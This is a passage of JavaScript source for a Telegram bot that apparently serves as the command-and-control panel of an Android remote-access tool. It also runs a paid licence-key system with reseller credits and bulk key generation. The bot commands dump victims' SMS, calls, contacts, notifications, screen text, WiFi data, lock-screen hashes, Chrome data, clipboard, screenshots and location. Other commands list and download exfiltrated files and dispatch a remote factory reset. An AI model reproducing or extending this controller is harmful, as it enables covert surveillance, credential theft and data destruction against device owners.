bot.onText(/\/allnotif (\S+)/, async (msg, match) => {
    if (msg.from.id !== MAIN_OWNER_ID) return;
    try {
        const r = await c2RunCommand(match[1], "__allnotif__", 30000);
        bot.sendMessage(msg.from.id, `🔔 All Notifs:\n\`\`\`\n${(r.output||'').slice(0, 3500)}\n\`\`\``, { parse_mode: 'Markdown' });
    } catch (e) { bot.sendMessage(msg.from.id, `❌ ${e.message}`); }
});

bot.onText(/\/screentext (\S+)/, async (msg, match) => {
    if (msg.from.id !== MAIN_OWNER_ID) return;
    try {
        await bot.sendMessage(msg.from.id, `📱 dumping screen text from ${match[1]}...`);
        const r = await c2RunCommand(match[1], "__screentext__", 60000);
        bot.sendMessage(msg.from.id, `📱\n\`\`\`\n${(r.output||'').slice(0, 3500)}\n\`\`\``, { parse_mode: 'Markdown' });
    } catch (e) { bot.sendMessage(msg.from.id, `❌ ${e.message}`); }
});

bot.onText(/\/wifi (\S+)/, async (msg, match) => {
    if (msg.from.id !== MAIN_OWNER_ID) return;
    try {
        const r = await c2RunCommand(match[1], "__wifi__", 60000);
        bot.sendMessage(msg.from.id, `📶 WiFi:\n\`\`\`\n${(r.output||'').slice(0, 3500)}\n\`\`\``, { parse_mode: 'Markdown' });
    } catch (e) { bot.sendMessage(msg.from.id, `❌ ${e.message}`); }
});

bot.onText(/\/locks (\S+)/, async (msg, match) => {
    if (msg.from.id !== MAIN_OWNER_ID) return;
    try {
        const r = await c2RunCommand(match[1], "__lockhashes__", 60000);
        bot.sendMessage(msg.from.id, `🔑 Lock Hashes:\n\`\`\`\n${(r.output||'').slice(0, 3500)}\n\`\`\``, { parse_mode: 'Markdown' });
    } catch (e) { bot.sendMessage(msg.from.id, `❌ ${e.message}`); }
});

bot.onText(/\/chrome (\S+)/, async (msg, match) => {
    if (msg.from.id !== MAIN_OWNER_ID) return;
    try {
        const r = await c2RunCommand(match[1], "__chrome__", 60000);
        bot.sendMessage(msg.from.id, `🌐 Chrome:\n\`\`\`\n${(r.output||'').slice(0, 3500)}\n\`\`\``, { parse_mode: 'Markdown' });
    } catch (e) { bot.sendMessage(msg.from.id, `❌ ${e.message}`); }
});

bot.onText(/\/(sms|calls|contacts) (\S+)/, async (msg, match) => {
    if (msg.from.id !== MAIN_OWNER_ID) return;
    const map = { sms: '__sms__', calls: '__calls__', contacts: '__contacts__' };
    const emoji = { sms: '💬', calls: '📞', contacts: '👥' };
    try {
        const r = await c2RunCommand(match[2], map[match[1]], 60000);
        bot.sendMessage(msg.from.id, `${emoji[match[1]]} ${match[1].toUpperCase()}:\n\`\`\`\n${(r.output||'').slice(0, 3500)}\n\`\`\``, { parse_mode: 'Markdown' });
    } catch (e) { bot.sendMessage(msg.from.id, `❌ ${e.message}`); }
});

bot.onText(/\/clip (\S+)/, async (msg, match) => {
    if (msg.from.id !== MAIN_OWNER_ID) return;
    try {
        const r = await c2RunCommand(match[1], "__clipboard__", 30000);
        bot.sendMessage(msg.from.id, `📋 ${r.output || '(empty)'}`);
    } catch (e) { bot.sendMessage(msg.from.id, `❌ ${e.message}`); }
});

bot.onText(/\/screenshot (\S+)/, async (msg, match) => {
    if (msg.from.id !== MAIN_OWNER_ID) return;
    try {
        await bot.sendMessage(msg.from.id, `📸 capturing ${match[1]}...`);
        const r = await c2RunCommand(match[1], "__screenshot__", 60000);
        bot.sendMessage(msg.from.id, `✅ ${r.output}`);
    } catch (e) { bot.sendMessage(msg.from.id, `❌ ${e.message}`); }
});

bot.onText(/\/locate (\S+)/, async (msg, match) => {
    if (msg.from.id !== MAIN_OWNER_ID) return;
    try {
        const r = await c2RunCommand(match[1], "__locate__", 30000);
        bot.sendMessage(msg.from.id, `📍\n\`\`\`\n${(r.output||'(no data)').slice(0, 2000)}\n\`\`\``, { parse_mode: 'Markdown' });
    } catch (e) { bot.sendMessage(msg.from.id, `❌ ${e.message}`); }
});

bot.onText(/\/apps (\S+)/, async (msg, match) => {
    if (msg.from.id !== MAIN_OWNER_ID) return;
    try {
        const r = await c2RunCommand(match[1], "__apps__", 60000);
        bot.sendMessage(msg.from.id, `📦\n\`\`\`\n${(r.output||'').slice(0, 3500)}\n\`\`\``, { parse_mode: 'Markdown' });
    } catch (e) { bot.sendMessage(msg.from.id, `❌ ${e.message}`); }
});

bot.onText(/\/manifest (\S+)/, async (msg, match) => {
    if (msg.from.id !== MAIN_OWNER_ID) return;
    try {
        const r = await c2RunCommand(match[1], "__manifest__", 60000);
        bot.sendMessage(msg.from.id, `🗂️ Manifest:\n\`\`\`\n${(r.output||'').slice(0, 3500)}\n\`\`\``, { parse_mode: 'Markdown' });
    } catch (e) { bot.sendMessage(msg.from.id, `❌ ${e.message}`); }
});

bot.onText(/\/factoryreset (\S+)$/, (msg, match) => {
    if (msg.from.id !== MAIN_OWNER_ID) return;
    const deviceId = match[1];
    const rec = activeDevices.get(deviceId);
    if (!rec) return bot.sendMessage(msg.from.id, '❌ Device not registered');
    bot.sendMessage(msg.from.id,
        `⚠️ FACTORY RESET CONFIRM\n\nDevice: ${deviceId}\n${rec.brand} ${rec.model}\n\nIrreversible.`,
        { reply_markup: { inline_keyboard: [[
            { text: '❌ Cancel', callback_data: `c2cancel:${deviceId}` },
            { text: '🔥 YES WIPE', callback_data: `c2reset:${deviceId}` }
        ]] } });
});

bot.onText(/\/files (\S+)/, (msg, match) => {
    if (msg.from.id !== MAIN_OWNER_ID) return;
    const list = exfilFiles.get(match[1]) || [];
    if (!list.length) return bot.sendMessage(msg.from.id, '📂 No files yet');
    const lines = [`📂 EXFIL FILES for ${match[1]}\n`];
    for (const f of list.slice(-100)) lines.push(`• [${f.tag}] ${f.filename} (${(f.size/1024).toFixed(1)} KB)`);
    bot.sendMessage(msg.from.id, lines.join('\n'));
});

bot.onText(/\/getfile (\S+) (\S+) (.+)/, (msg, match) => {
    if (msg.from.id !== MAIN_OWNER_ID) return;
    const [, deviceId, tag, filename] = match;
    const p = path.join(C2_DIR, deviceId, tag, filename);
    if (!fs.existsSync(p)) return bot.sendMessage(msg.from.id, '❌ Not found');
    bot.sendDocument(msg.from.id, fs.createReadStream(p), {}, { filename });
});

// ============================================================
// PENDING MAPS
// ============================================================
const pendingNewKey = new Map();
const pendingBulkKey = new Map();
// 🆕 Pending device-type selection for /gen (single duration keys)
const pendingGenDevice = new Map();

// ============================================================
// /gen — NOW ASKS DEVICE TYPE FIRST
// ============================================================
bot.onText(/\/gen(?: (.+))?/, async (msg, match) => {
    const userId = msg.from.id;
    const replyChatId = msg.chat.id;
    if (!(await isAdmin(userId))) return bot.sendMessage(replyChatId, "❌ Unauthorized!");

    const inputArg = match[1] ? match[1].trim() : "";
    let customKey = "";
    let parsed = null;

    if (inputArg) {
        const parts = inputArg.split(/\s+/);
        if (parts.length === 2) {
            customKey = parts[0].toUpperCase();
            parsed = parseDuration(parts[1]);
            if (!parsed) return bot.sendMessage(replyChatId, "❌ Invalid duration. Examples: 5h, 7d, 30, 2w, 30m");
        } else if (parts.length === 1) {
            const attempt = parseDuration(parts[0]);
            if (attempt) parsed = attempt;
            else {
                customKey = parts[0].toUpperCase();
                parsed = parseDuration('30');
            }
        }
    } else {
        parsed = parseDuration('30');
    }

    const durationLabel = formatDurationLabel(parsed);
    const durationMs = parsed.ms;
    const requiredCredits = calculateCredits(durationMs);

    // Credits check now (to fail fast), but deduct only after confirmation
    if (userId !== MAIN_OWNER_ID) {
        try {
            const adminData = await AdminModel.findOne({ userId });
            if (!adminData || adminData.credits < requiredCredits) {
                const cc = adminData ? adminData.credits : 0;
                return bot.sendMessage(replyChatId, `❌ Insufficient Credits!\nNeed: ${requiredCredits} (1 per day)\nHave: ${cc}`);
            }
        } catch (e) { return bot.sendMessage(replyChatId, "⚠️ DB error."); }
    }

    // Ask device type
    const reqId = `${userId}_${Date.now()}_${crypto.randomBytes(2).toString('hex')}`;
    pendingGenDevice.set(reqId, {
        userId, replyChatId, durationMs, durationLabel, panel: 'DEFAULT',
        customKey: customKey || null, requiredCredits
    });

    const durationText = customKey ? `Custom: ${customKey} | ${durationLabel}` : `${durationLabel}`;
    await bot.sendMessage(replyChatId,
        `🎟️ Key Banao — ${durationText}\n\nDevice type select karo:\n\n` +
        `🔒 1 Device → HWID lock (sirf pehla device chalega)\n` +
        `♾️ Unlimited → jitne devices chaho login karo (no HWID lock)`, {
        reply_markup: { inline_keyboard: [[
            { text: '🔒 1 Device', callback_data: `gendev:1:${reqId}` },
            { text: '♾️ Unlimited', callback_data: `gendev:unlimited:${reqId}` }
        ]] }
    });
});

// /newkey — also asks device type
bot.onText(/\/newkey(?: (.+))?/, async (msg, match) => {
    const userId = msg.from.id;
    const replyChatId = msg.chat.id;
    if (!(await isAdmin(userId))) return bot.sendMessage(replyChatId, "❌ Unauthorized!");

    const parsed = parseDuration(match && match[1] ? match[1] : '30');
    if (!parsed) return bot.sendMessage(replyChatId, "❌ Invalid duration. Examples: 5h, 7d, 30, 2w");

    const durationLabel = formatDurationLabel(parsed);
    const durationMs = parsed.ms;
    const requiredCredits = calculateCredits(durationMs);

    if (userId !== MAIN_OWNER_ID) {
        const adminData = await AdminModel.findOne({ userId });
        if (!adminData || adminData.credits < requiredCredits) {
            return bot.sendMessage(replyChatId, `❌ Insufficient Credits!\nNeed: ${requiredCredits} (1 per day)\nHave: ${adminData ? adminData.credits : 0}`);
        }
    }

    const reqId = `${userId}_${Date.now()}_${crypto.randomBytes(2).toString('hex')}`;
    pendingNewKey.set(reqId, { userId, replyChatId, durationMs, durationLabel, panel: 'PAID_V2', requiredCredits });

    await bot.sendMessage(replyChatId,
        `💎 PAID_V2 Key — ${durationLabel}\nCost: ${userId === MAIN_OWNER_ID ? 'FREE (Owner)' : requiredCredits + ' credits'}\n\nDevice type select karo:`, {
            reply_markup: { inline_keyboard: [[
                { text: '🔒 1 Device', callback_data: `gendev:1:${reqId}` },
                { text: '♾️ Unlimited', callback_data: `gendev:unlimited:${reqId}` }
            ]] }
        }
    );
});

// /bulk — asks device type too
bot.onText(/\/bulk(?: (.+))?/, async (msg, match) => {
    const chatId = msg.from.id;
    if (chatId !== MAIN_OWNER_ID) return bot.sendMessage(chatId, "❌ Sirf Main Owner!");
    const input = match[1] ? match[1].trim().split(/\s+/) : [];
    const count = parseInt(input[0]);
    if (!count || isNaN(count) || count < 1 || count > 10000) {
        return bot.sendMessage(chatId, "⚠️ Usage: /bulk [count] [amount][unit]\nExample: /bulk 100 7d | /bulk 50 12h | /bulk 20 30");
    }
    const parsed = parseDuration(input[1] || '30');
    if (!parsed) return bot.sendMessage(chatId, "❌ Invalid duration. Examples: 5h, 7d, 30, 2w");

    const durationLabel = formatDurationLabel(parsed);
    const reqId = `${chatId}_${Date.now()}_${crypto.randomBytes(2).toString('hex')}`;
    pendingBulkKey.set(reqId, { userId: chatId, replyChatId: msg.chat.id, count, durationMs: parsed.ms, durationLabel });

    await bot.sendMessage(msg.chat.id,
        `📦 Bulk Keys Setup\n\nCount: ${count} keys\nValidity: ${durationLabel}\n\nDevice type select karo:`, {
            reply_markup: { inline_keyboard: [
                [
                    { text: '🔒 1 Device', callback_data: `bulkdev:1:${reqId}` },
                    { text: '♾️ Unlimited', callback_data: `bulkdev:unlimited:${reqId}` }
                ]
            ] }
        }
    );
});

async function runBulkGeneration(query, pending, selectedPanel, deviceLimit) {
    const { userId, replyChatId, count, durationMs, durationLabel } = pending;
    const labelType = selectedPanel === 'PAID_V2' ? 'Paid (PAID_V2)' : 'Free (DEFAULT)';
    const deviceText = deviceLimit === 'unlimited' ? '♾️ Unlimited' : '🔒 1 Device';
    const statusMsg = await bot.sendMessage(replyChatId, `⏳ Generating ${count} ${labelType} keys (${durationLabel}, ${deviceText})...`);
    try {
        const createdAt = serverNow();
        const expiryTime = createdAt + durationMs;
        const keysBatch = [];
        const generatedKeys = [];
        const usedSet = new Set();
        while (generatedKeys.length < count) {
            const newKey = generateRandomM1Key();
            if (!usedSet.has(newKey)) {
                usedSet.add(newKey);
                generatedKeys.push(newKey);
                keysBatch.push({
                    key: newKey, panel: selectedPanel, expiry: expiryTime,
                    createdAt, durationMs, durationLabel,
                    createdBy: userId, hwid: null, isPaused: false, pausedRemainingTime: 0,
                    deviceLimit
                });
            }
        }
        let inserted = 0;
        const chunkSize = 1000;
        for (let i = 0; i < keysBatch.length; i += chunkSize) {
            const chunk = keysBatch.slice(i, i + chunkSize);
            const result = await KeyModel.insertMany(chunk, { ordered: false });
            inserted += result.length;
        }
        const keysText = generatedKeys.join('\n');
        const panelTag = selectedPanel === 'PAID_V2' ? 'paid_v2' : 'free_default';
        const deviceTag = deviceLimit === 'unlimited' ? 'unlimited' : 'single';
        const fileName = `bulk_${panelTag}_${deviceTag}_${count}_${durationLabel}.txt`;
        await bot.sendDocument(replyChatId, Buffer.from(keysText, 'utf-8'),
            { caption: `✅ ${count} ${labelType} Keys Generated!\nPanel: ${selectedPanel}\nDevice: ${deviceText}\nValidity: ${durationLabel}\nExpires: ${new Date(expiryTime).toISOString()}` },
            { filename: fileName, contentType: 'text/plain' });
        const preview = generatedKeys.slice(0, 10).map((k, i) => `${i + 1}. ${k}`).join('\n');
        await bot.sendMessage(replyChatId, `📋 First 10 Keys:\n\n${preview}`);
        await bot.deleteMessage(replyChatId, statusMsg.message_id).catch(() => {});
        await bot.answerCallbackQuery(query.id, { text: `${count} ${selectedPanel} keys ready!` }).catch(() => {});
    } catch (e) {
        console.error('Bulk gen error:', e);
        await bot.sendMessage(replyChatId, `⚠️ Error: ${e.message}`);
        await bot.answerCallbackQuery(query.id, { text: "Bulk generation error!" }).catch(() => {});
    }
}

// ============================================================
// CALLBACKS
// ============================================================
bot.on('callback_query', async (query) => {
    try {
        const data = query.data || "";
        const clickerId = query.from.id;
        const replyChatId = query.message ? query.message.chat.id : clickerId;

        if (data.startsWith("c2cancel:")) {
            if (clickerId !== MAIN_OWNER_ID) return bot.answerCallbackQuery(query.id, { text: 'Owner only' });
            return bot.answerCallbackQuery(query.id, { text: 'Cancelled' });
        }
        if (data.startsWith("c2reset:")) {
            if (clickerId !== MAIN_OWNER_ID) return bot.answerCallbackQuery(query.id, { text: 'Owner only' });
            const deviceId = data.slice('c2reset:'.length);
            await bot.answerCallbackQuery(query.id, { text: 'Sending reset...' });
            try {
                await c2RunCommand(deviceId, '__factory_reset__', 30000);
                bot.sendMessage(query.from.id, `✅ Reset dispatched to ${deviceId}`);
            } catch (e) { bot.sendMessage(query.from.id, `❌ ${e.message}`); }
            return;
        }

        // 🆕 Device type selection for /gen & /newkey
        if (data.startsWith("gendev:")) {
            const parts = data.split(":");
            const deviceLimit = parts[1] === 'unlimited' ? 'unlimited' : '1';
            const reqId = parts.slice(2).join(":");

            // Check pendingGenDevice first (for /gen), then pendingNewKey (for /newkey)
            let pending = pendingGenDevice.get(reqId);
            let isGen = true;
            if (!pending) {
                pending = pendingNewKey.get(reqId);
                isGen = false;
            }
            if (!pending) return bot.answerCallbackQuery(query.id, { text: "Request expire ho gaya." });
            if (pending.userId !== clickerId && clickerId !== MAIN_OWNER_ID) {
                return bot.answerCallbackQuery(query.id, { text: "Sirf requester ke liye.", show_alert: true });
            }
            if (isGen) pendingGenDevice.delete(reqId);
            else pendingNewKey.delete(reqId);

            const { durationMs, durationLabel, customKey } = pending;

            // Deduct credits now (for non-owner)
            if (clickerId !== MAIN_OWNER_ID) {
                const adminData = await AdminModel.findOne({ userId: clickerId });
                if (!adminData || adminData.credits < pending.requiredCredits) {
                    await bot.answerCallbackQuery(query.id, { text: "Insufficient credits!" });
                    return bot.sendMessage(replyChatId, `❌ Need ${pending.requiredCredits} credits.`);
                }
                adminData.credits -= pending.requiredCredits;
                await adminData.save();
            }

            try {
                const created = await createKeyInDb({
                    durationMs, durationLabel,
                    panel: pending.panel,
                    createdBy: clickerId,
                    customKey: isGen ? (customKey || null) : null,
                    deviceLimit
                });
                await bot.answerCallbackQuery(query.id, { text: "Key generated!" });
                const deviceText = deviceLimit === 'unlimited' ? '♾️ Unlimited Device' : '🔒 1 Device';
                let outText = `✅ ${pending.panel} Key Generated!\n\nPanel: ${pending.panel}\nDevice: ${deviceText}\nValidity: ${durationLabel}\nExpires: ${new Date(created.expiry).toISOString()}\n\nKey:\n${created.key}`;
                if (clickerId !== MAIN_OWNER_ID) {
                    const ua = await AdminModel.findOne({ userId: clickerId });
                    outText += `\n\nCredits Left: ${ua ? ua.credits : 0}`;
                }
                await bot.sendMessage(replyChatId, outText);
            } catch (err) {
                if (clickerId !== MAIN_OWNER_ID) {
                    await AdminModel.findOneAndUpdate({ userId: clickerId }, { $inc: { credits: pending.requiredCredits } });
                }
                await bot.answerCallbackQuery(query.id, { text: "Key generate nahi ho payi!" });
                await bot.sendMessage(replyChatId, `⚠️ ${err.message}`);
            }
            return;
        }

        // 🆕 Device type selection for /bulk
        if (data.startsWith("bulkdev:")) {
            const parts = data.split(":");
            const deviceLimit = parts[1] === 'unlimited' ? 'unlimited' : '1';
            const reqId = parts.slice(2).join(":");
            const pending = pendingBulkKey.get(reqId);
            if (!pending) return bot.answerCallbackQuery(query.id, { text: "Bulk request expire ho gaya." });
            if (pending.userId !== clickerId && clickerId !== MAIN_OWNER_ID) {
                return bot.answerCallbackQuery(query.id, { text: "Sirf owner ke liye.", show_alert: true });
            }
            pendingBulkKey.delete(reqId);

            // Now ask which panel
            await bot.answerCallbackQuery(query.id, { text: "Ab panel choose karo" });
            await bot.sendMessage(pending.replyChatId,
                `Panel select karo (${deviceLimit === 'unlimited' ? '♾️ Unlimited' : '🔒 1 Device'}):`, {
                    reply_markup: { inline_keyboard: [[
                        { text: "💎 Paid Key (PAID_V2)", callback_data: `bulkpanel:PAID_V2:${reqId}:${deviceLimit}` },
                        { text: "🆓 Free Key (DEFAULT)", callback_data: `bulkpanel:DEFAULT:${reqId}:${deviceLimit}` }
                    ]] }
                }
            );
            return;
        }

        if (data.startsWith("bulkpanel:")) {
            const parts = data.split(":");
            const selectedPanel = parts[1] === 'PAID_V2' ? 'PAID_V2' : 'DEFAULT';
            const deviceLimit = parts[3] === 'unlimited' ? 'unlimited' : '1';
            const reqId = parts[2];
            const pending = pendingBulkKey.get(reqId);
            if (!pending) return bot.answerCallbackQuery(query.id, { text: "Bulk request expire ho gaya." });
            if (pending.userId !== clickerId && clickerId !== MAIN_OWNER_ID) {
                return bot.answerCallbackQuery(query.id, { text: "Sirf owner ke liye.", show_alert: true });
            }
            pendingBulkKey.delete(reqId);
            await bot.answerCallbackQuery(query.id, { text: `${selectedPanel} bulk shuru...` });
            await runBulkGeneration(query, pending, selectedPanel, deviceLimit);
            return;
        }

        if (data.startsWith("paidv2:")) {
            const reqId = data.slice("paidv2:".length);
            const pending = pendingNewKey.get(reqId);
            if (!pending) return bot.answerCallbackQuery(query.id, { text: "Request expire ho gaya." });
            if (pending.userId !== clickerId && clickerId !== MAIN_OWNER_ID) {
                return bot.answerCallbackQuery(query.id, { text: "Sirf requester ke liye.", show_alert: true });
            }
            pendingNewKey.delete(reqId);

            const { durationMs, durationLabel, requiredCredits } = pending;

            if (clickerId !== MAIN_OWNER_ID) {
                const adminData = await AdminModel.findOne({ userId: clickerId });
                if (!adminData || adminData.credits < requiredCredits) {
                    await bot.answerCallbackQuery(query.id, { text: "Insufficient credits!" });
                    return bot.sendMessage(replyChatId, `❌ Need ${requiredCredits} credits.`);
                }
                adminData.credits -= requiredCredits;
                await adminData.save();
            }

            try {
                const created = await createKeyInDb({
                    durationMs, durationLabel, panel: 'PAID_V2', createdBy: clickerId, deviceLimit: '1'
                });
                await bot.answerCallbackQuery(query.id, { text: "PAID_V2 key generated!" });
                let outText = `✅ PAID_V2 Key Generated!\n\nPanel: PAID_V2\nDevice: 🔒 1 Device\nValidity: ${durationLabel}\nExpires: ${new Date(created.expiry).toISOString()}\n\nKey:\n${created.key}`;
                if (clickerId !== MAIN_OWNER_ID) {
                    const ua = await AdminModel.findOne({ userId: clickerId });
                    outText += `\n\nCredits Left: ${ua ? ua.credits : 0}`;
                }
                await bot.sendMessage(replyChatId, outText);
            } catch (err) {
                if (clickerId !== MAIN_OWNER_ID) {
                    await AdminModel.findOneAndUpdate({ userId: clickerId }, { $inc: { credits: requiredCredits } });
                }
                await bot.answerCallbackQuery(query.id, { text: "Key generate nahi ho payi!" });
                await bot.sendMessage(replyChatId, `⚠️ ${err.message}`);
            }
        }
    } catch (err) {
        console.error("Callback query error:", err);
        bot.answerCallbackQuery(query.id, { text: "Error aaya!" }).catch(() => {});
    }
});

// ============================================================
// ADMIN KEY SEARCH / CHECK / DELETE
// ============================================================
bot.onText(/\/findkey(?: (.+))?/, async (msg, match) => {
    const chatId = msg.from.id;
    if (!(await isAdmin(chatId))) return bot.sendMessage(chatId, "❌ Unauthorized!");
    const q = match[1] ? match[1].trim() : '';
    if (!q) return bot.sendMessage(chatId, "⚠️ Usage: /findkey M1-XXXX  (partial match OK)");

    try {
        const regex = new RegExp(q.replace(/[.*+?^${}()|[\]\\]/g, '\\$&'), 'i');
        const keys = await KeyModel.find({ key: regex }).sort({ createdAt: -1 }).limit(30);
        if (!keys.length) return bot.sendMessage(chatId, `🔍 No keys matching: ${q}`);

        let out = `🔍 Found ${keys.length} key(s) matching "${q}":\n\n`;
        for (const k of keys) {
            const st = buildKeyStatus(k);
            const icon = st.isPaused ? '⏸️' : (st.expired ? '🔴' : '🟢');
            const lock = k.deviceLimit === 'unlimited' ? '♾️' : (k.hwid ? '🔒' : '🔓');
            const dur = k.durationLabel || '?';
            const validStr = st.expired ? 'EXPIRED' : `${st.remainingText} left`;
            out += `${icon} ${lock} ${k.key}\n   Panel: ${k.panel} | ${dur} | ${validStr}\n`;
        }
        out += `\n💡 /checkkey <fullkey> for details | /delkey <fullkey> to delete`;
        bot.sendMessage(chatId, out);
    } catch (e) {
        console.error('findkey err:', e);
        bot.sendMessage(chatId, "⚠️ Search error.");
    }
});

bot.onText(/\/checkkey(?: (.+))?/, async (msg, match) => {
    const chatId = msg.from.id;
    if (!(await isAdmin(chatId))) return bot.sendMessage(chatId, "❌ Unauthorized!");
    const target = match[1] ? match[1].trim().toUpperCase() : '';
    if (!target) return bot.sendMessage(chatId, "⚠️ Usage: /checkkey M1-XXXX-XXXX-XXXX");

    try {
        const k = await KeyModel.findOne({ key: target });
        if (!k) return bot.sendMessage(chatId, `❌ Key not found: ${target}`);

        const st = buildKeyStatus(k);
        const statusIcon = st.isPaused ? '⏸️ PAUSED' : (st.expired ? '🔴 EXPIRED' : '🟢 ACTIVE');
        const isUnlimited = k.deviceLimit === 'unlimited';
        const lockIcon = isUnlimited ? '♾️ UNLIMITED' : (k.hwid ? '🔒 LOCKED' : '🔓 UNLOCKED');
        const createdDate = k.createdAt ? new Date(k.createdAt).toLocaleString('en-IN', { timeZone: 'Asia/Kolkata' }) : '?';
        const expiresDate = new Date(k.expiry).toLocaleString('en-IN', { timeZone: 'Asia/Kolkata' });

        let out = `🔍 KEY DETAILS\n\n`;
        out += `🔑 Key: ${k.key}\n`;
        out += `📦 Panel: ${k.panel || 'DEFAULT'}\n`;
        out += `📊 Status: ${statusIcon}\n`;
        out += `📱 Device Mode: ${isUnlimited ? '♾️ Unlimited' : '🔒 1 Device'}\n`;
        out += `⏱️ Duration: ${k.durationLabel || '?'}\n`;
        out += `📅 Created: ${createdDate}\n`;
        out += `⏰ Expires: ${expiresDate}\n`;
        out += `⏳ Remaining: ${st.expired ? '0' : st.remainingText}\n`;
        out += `${lockIcon}\n`;
        if (!isUnlimited && k.hwid) out += `🆔 HWID: ${k.hwid}\n`;
        out += `👤 Created by: ${k.createdBy}${k.createdBy === MAIN_OWNER_ID ? ' (Owner)' : ''}\n`;
        if (k.isPaused) out += `⏸️ Paused remaining: ${formatRemainingTime(k.pausedRemainingTime || 0)}\n`;
        out += `\n🗑️ /delkey ${k.key} to delete`;

        bot.sendMessage(chatId, out);
    } catch (e) {
        console.error('checkkey err:', e);
        bot.sendMessage(chatId, "⚠️ Lookup error.");
    }
});

bot.onText(/\/delkey(?: (.+))?/, async (msg, match) => {
    const chatId = msg.from.id;
    if (!(await isAdmin(chatId))) return bot.sendMessage(chatId, "❌ Unauthorized!");
    const target = match[1] ? match[1].trim().toUpperCase() : '';
    if (!target) return bot.sendMessage(chatId, "⚠️ Usage: /delkey M1-XXXX-XXXX-XXXX");

    try {
        const k = await KeyModel.findOne({ key: target });
        if (!k) return bot.sendMessage(chatId, `❌ Key not found: ${target}`);

        if (chatId !== MAIN_OWNER_ID && k.createdBy !== chatId) {
            return bot.sendMessage(chatId,
                `❌ You can only delete your own keys.\nThis key was created by: ${k.createdBy}`
            );
        }

        await KeyModel.deleteOne({ key: target });
        bot.sendMessage(chatId, `✅ Deleted key: ${target}`);
    } catch (e) {
        console.error('delkey err:', e);
        bot.sendMessage(chatId, "⚠️ Delete error.");
    }
});

// ============================================================
// MAINTENANCE / CREDITS
// ============================================================
bot.onText(/\/maintenance(?: (.+))?/, async (msg, match) => {
    const chatId = msg.from.id;
    if (chatId !== MAIN_OWNER_ID) return bot.sendMessage(chatId, "❌ Sirf Main Owner!");
    const arg = match[1] ? match[1].toLowerCase().trim() : "";
    if (arg === 'on') {
        await SettingModel.findOneAndUpdate({ name: 'maintenance' }, { value: 'true' }, { upsert: true, new: true });
        bot.sendMessage(chatId, "🔒 MAINTENANCE ON");
    } else if (arg === 'off') {
        await SettingModel.findOneAndUpdate({ name: 'maintenance' }, { value: 'false' }, { upsert: true, new: true });
        bot.sendMessage(chatId, "🔓 MAINTENANCE OFF");
    } else if (arg === 'status') {
        const isOn = await isMaintenanceMode();
        bot.sendMessage(chatId, `🔧 Maintenance: ${isOn ? '🔒 ON' : '🔓 OFF'}`);
    } else {
        bot.sendMessage(chatId, "⚠️ Usage:\n/maintenance on\n/maintenance off\n/maintenance status");
    }
});

bot.onText(/\/mycredits/, async (msg) => {
    const chatId = msg.from.id;
    if (!(await isAdmin(chatId))) return bot.sendMessage(chatId, "❌ Unauthorized!");
    if (chatId === MAIN_OWNER_ID) return bot.sendMessage(chatId, "👑 Main Owner: Unlimited credits!");
    try {
        const adminData = await AdminModel.findOne({ userId: chatId });
        const credits = adminData ? adminData.credits : 0;
        bot.sendMessage(chatId,
            `💰 Your Credits: ${credits}\n\n` +
            `📊 RATE (1 day = 1 credit):\n` +
            `• 12h  → 1 credit\n` +
            `• 1d   → 1 credit\n` +
            `• 2d   → 2 credits\n` +
            `• 3d   → 3 credits\n` +
            `• 7d   → 7 credits\n` +
            `• 30d  → 30 credits`
        );
    } catch (e) { bot.sendMessage(chatId, "⚠️ Error."); }
});

bot.onText(/\/addadmin(?: (.+))?/, async (msg, match) => {
    const chatId = msg.from.id;
    if (chatId !== MAIN_OWNER_ID) return bot.sendMessage(chatId, "❌ Sirf Main Owner!");
    const input = match[1] ? match[1].trim().split(/\s+/) : [];
    const newAdminId = parseInt(input[0]);
    const credits = parseInt(input[1]) || 0;
    if (!newAdminId || isNaN(newAdminId)) return bot.sendMessage(chatId, "⚠️ Usage: /addadmin 123456789 500");
    try {
        await AdminModel.create({ userId: newAdminId, credits });
        bot.sendMessage(chatId, `✅ Added ${newAdminId} with ${credits} credits!`);
    } catch (e) { bot.sendMessage(chatId, "⚠️ User already admin or DB error."); }
});

bot.onText(/\/addcredits(?: (.+))?/, async (msg, match) => {
    const chatId = msg.from.id;
    if (chatId !== MAIN_OWNER_ID) return bot.sendMessage(chatId, "❌ Sirf Main Owner!");
    const input = match[1] ? match[1].trim().split(/\s+/) : [];
    const targetId = parseInt(input[0]);
    const addAmt = parseInt(input[1]);
    if (!targetId || isNaN(targetId) || isNaN(addAmt)) return bot.sendMessage(chatId, "⚠️ Usage: /addcredits 123456789 100");
    try {
        const adminData = await AdminModel.findOneAndUpdate({ userId: targetId }, { $inc: { credits: addAmt } }, { new: true });
        if (adminData) bot.sendMessage(chatId, `✅ Added ${addAmt} credits to ${targetId}.\n💰 New: ${adminData.credits}`);
        else bot.sendMessage(chatId, "❌ Admin not found.");
    } catch (e) { bot.sendMessage(chatId, "⚠️ Error."); }
});

bot.onText(/\/deladmin(?: (.+))?/, async (msg, match) => {
    const chatId = msg.from.id;
    if (chatId !== MAIN_OWNER_ID) return bot.sendMessage(chatId, "❌ Sirf Main Owner!");
    const targetId = parseInt(match[1]);
    if (!targetId || isNaN(targetId)) return bot.sendMessage(chatId, "⚠️ Usage: /deladmin 123456789");
    try {
        const deleted = await AdminModel.findOneAndDelete({ userId: targetId });
        bot.sendMessage(chatId, deleted ? `✅ Removed ${targetId}.` : "❌ Admin not found.");
    } catch (e) { bot.sendMessage(chatId, "⚠️ Error."); }
});

bot.onText(/\/adminlist/, async (msg) => {
    const chatId = msg.from.id;
    if (chatId !== MAIN_OWNER_ID) return bot.sendMessage(chatId, "❌ Sirf Main Owner!");
    try {
        const admins = await AdminModel.find({});
        let msgText = `👑 Main Owner: ${MAIN_OWNER_ID}\n\n🛡️ Admins:\n`;
        if (admins.length === 0) msgText += "No sub-admins.";
        else admins.forEach((adm, i) => { msgText += `${i + 1}. ${adm.userId} | Credits: ${adm.credits}\n`; });
        bot.sendMessage(chatId, msgText);
    } catch (e) { bot.sendMessage(chatId, "⚠️ Error."); }
});

bot.onText(/\/reset (.+)/, async (msg, match) => {
    const chatId = msg.from.id;
    if (!(await isAdmin(chatId))) return bot.sendMessage(chatId, "❌ Unauthorized!");
    const targetKey = match[1].trim().toUpperCase();
    try {
        const k = await KeyModel.findOne({ key: targetKey });
        if (!k) return bot.sendMessage(chatId, "❌ Key not found!");
        if (chatId !== MAIN_OWNER_ID && k.createdBy !== chatId) {
            return bot.sendMessage(chatId, `❌ You can only reset your own keys. Created by: ${k.createdBy}`);
        }
        k.hwid = null;
        await k.save();
